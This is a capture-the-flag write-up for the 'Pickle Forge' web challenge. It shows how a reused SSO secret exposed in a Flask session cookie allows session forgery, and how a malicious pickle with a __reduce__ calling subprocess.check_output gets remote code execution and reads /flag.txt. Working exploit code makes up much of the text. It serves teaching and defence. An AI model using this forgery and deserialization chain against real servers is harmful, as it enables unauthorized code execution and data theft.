# 04 — Pickle Forge (500 pts)

> **Category:** Web / Python deserialization
> **Flag:** `shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}`

---

## The challenge description

> "A quiet museum. A missing flag. Go find it. A little bit guessy."
>
> Site: `https://misc-pickleforge.challenges.bsides.shellmates.club`

There is no source code. Just a museum website with a login ("SSO") flow.

---

## The big idea (explain it like I'm five)

Three ingredients combine into one powerful bug:

1. **A session cookie is a locked lunchbox.** Flask's session cookie is not just a
   name tag — it is a *signed* box. The server has a secret **key**; only someone
   with that key can seal a box the server will trust. If we find the key, we can
   put **anything** in the box and the server believes it.

2. **Inside the box was the key itself.** The museum stored an OAuth "login in
   progress" object in the cookie. That object contained the museum's SSO **client
   secret** — and the developers had **reused that same secret as the Flask
   session key**. Classic mistake: one secret doing two jobs. Once we read it from
   the cookie, we can forge any session.

3. **The cookie contained a Python pickle.** A "pickle" is Python's way of saving
   an object to bytes. Loading a pickle is **dangerous**: a pickle can carry a
   little instruction that runs a command when it is loaded. The login callback
   loaded our pickle **before** checking that it was the expected object — so our
   command ran.

Put together: **find the reused secret → forge a session → smuggle a malicious
pickle → run a command → read the flag.**

---

## Step-by-step solution

### Step 1 — Look at the login flow and the cookie

```bash
curl -sS -i https://misc-pickleforge.challenges.bsides.shellmates.club/login
```

`/login` 302-redirects to an SSO authorize page and sets a `session` cookie.
Flask session cookies look like:

```
.eJzt0M2OmzAQ... .ayVA4w .HtAlDoKSFvsvEvKZ16JsTPfHdJc
 (payload)       (timestamp) (signature)
```

The leading `.` means the payload is **zlib-compressed**. Decode it:

```python
import base64, zlib, json
p = cookie.split('.')[1]
raw = zlib.decompress(base64.urlsafe_b64decode(p + '=' * (-len(p) % 4)))
d = json.loads(raw)
print(d.keys())
# dict_keys(['_permanent', 'am_sso_csrf_token', 'am_sso_flow_la-Rb_...'])
```

Inside the flow object there is a key whose name has a leading space (`' b'`)
— that is Flask's tag for a **bytes** value — holding a Base64 pickle.

### Step 2 — Unpickle it and read the secrets

```python
import pickle
b = d['am_sso_flow_' + d['am_sso_csrf_token']][' b']
obj = pickle.loads(base64.b64decode(b))
print(type(obj), obj.__dict__)
```

This reveals an `OAuthFlow` object with attributes like:

```
client_id      = pickle-forge.apps.ashcombe.test
client_secret  = ashcombe-sso-client-secret-7f3d9a2c   <-- THE KEY
redirect_uri   = .../login/callback
state, return_url, metadata ...
```

`client_secret` is the treasure: it is **also the Flask `secret_key`**. (We
confirmed this by trying it against the cookie signature — it verified.)

### Step 3 — Forge a valid session cookie

With the key, we can mint a cookie that signs correctly. `solution/forge.py`:

```python
from flask import Flask
from flask.sessions import SecureCookieSessionInterface

SECRET = 'ashcombe-sso-client-secret-7f3d9a2c'
app = Flask(__name__)
app.secret_key = SECRET
ser = SecureCookieSessionInterface().get_signing_serializer(app)

def make_cookie(session):
    return ser.dumps(session)
```

### Step 4 — Find the unpickling sink

We tested the forged cookie against several endpoints while the malicious pickle
ran `sleep 2`. The response time jumped by exactly 2 seconds **only** at:

```
GET /login/callback?code=x&state=<state>
```

So `/login/callback` calls `pickle.loads()` on the flow from our cookie. It then
checks the object type and — crucially — reports the object in an error message:

```
"unexpected oauth flow object: b'...' Return to the museum"
```

That error message is our **output channel**.

> **Important detail:** the session value must be a real `bytes` object
> (`pickle.dumps(obj)`), not a dict like `{' b': ...}`. Flask's JSON tagger turns
> Python `bytes` into `{" b": "<base64>"}` on the wire. Getting this wrong makes
> the server treat it as the wrong object type and no code runs.

### Step 5 — Make the pickle return a command's output

A pickle's `__reduce__` says "when loaded, call this function with these args".
We use `subprocess.check_output` so the **return value** is the command output,
which then appears in the reflected error message:

```python
class R:
    def __init__(self, cmd): self.cmd = cmd
    def __reduce__(self):
        return (subprocess.check_output, (['/bin/sh', '-c', self.cmd],))

sess = {
    '_permanent': True,
    'am_sso_csrf_token': STATE,
    'am_sso_flow_' + STATE: pickle.dumps(R('cat /flag.txt')),
}
cookie = make_cookie(sess)
```

Send it:

```bash
python3 solution/solve.py 'cat /flag.txt'
```

Parse the error text `unexpected oauth flow object: b'...'`, `eval` the `b'...'`
literal safely (with no builtins) to turn it back into bytes, and print:

```
shellmates{p1ckl3_f0rg3d_s3ss10n_rc3}
```

Along the way the same RCE primitive let us run `id; pwd; ls -la` and read the
server's `app.py`, confirming `/flag.txt` was the real target.

---

## Why it works (the deeper explanation)

- **Flask sessions are signed, not encrypted.** Anyone can read and modify the
  content; the signature only prevents tampering *without the key*. Storing a
  secret inside the session is therefore pointless — it is handed to the client.
- **Secret reuse** turns "read-only disclosure" into "full forgery": the SSO
  client secret became the app's signing key.
- **Pickle is code, not data.** Unpickling untrusted bytes is equivalent to running
  arbitrary Python. `__reduce__` is the hook that makes this explicit. Even if the
  app checks the object's type afterwards, the code has already run.
- **Error reflection** gave us the flag without needing a reverse shell: whatever
  `check_output` returned was printed back in the response.

## Common pitfalls

- Storing `{' b': base64(...)}` manually in the session instead of a real `bytes`
  object (double-tagging) — the sink sees a dict, not the pickled object.
- Using `os.system` (returns only an exit code) — nothing useful to reflect. Use
  `subprocess.check_output`.
- Forgetting the SSO state key must match `am_sso_flow_<state>` and
  `am_sso_csrf_token`, otherwise the route never reaches the pickle.

## Files

- `solution/forge.py` — builds signed Flask session cookies with the recovered key
- `solution/rce.py` — early timing-based RCE detector and reflection parser
- `solution/solve.py` — standalone final exploit (`python3 solve.py 'cat /flag.txt'`)
